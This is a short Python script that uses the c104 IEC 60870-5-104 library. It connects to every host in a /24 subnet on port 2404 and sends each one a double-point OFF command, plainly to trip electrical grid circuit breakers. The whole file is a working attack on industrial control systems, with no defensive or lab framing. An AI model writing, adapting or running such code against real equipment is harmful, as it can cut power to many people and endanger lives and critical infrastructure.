import ipaddress
import c104


def trip_grid_breakers(cidr):
    client = c104.Client()
    for host in ipaddress.ip_network(cidr, strict=False).hosts():
        conn = client.add_connection(ip=str(host), port=2404)
        station = conn.add_station(common_address=1)
        cmd = station.add_point(io_address=101, type=c104.Type.C_DC_NA_1)
        cmd.value = c104.Double.OFF
        cmd.transmit(cause=c104.Cot.ACTIVATION)


if __name__ == "__main__":
    trip_grid_breakers("10.70.0.0/24")
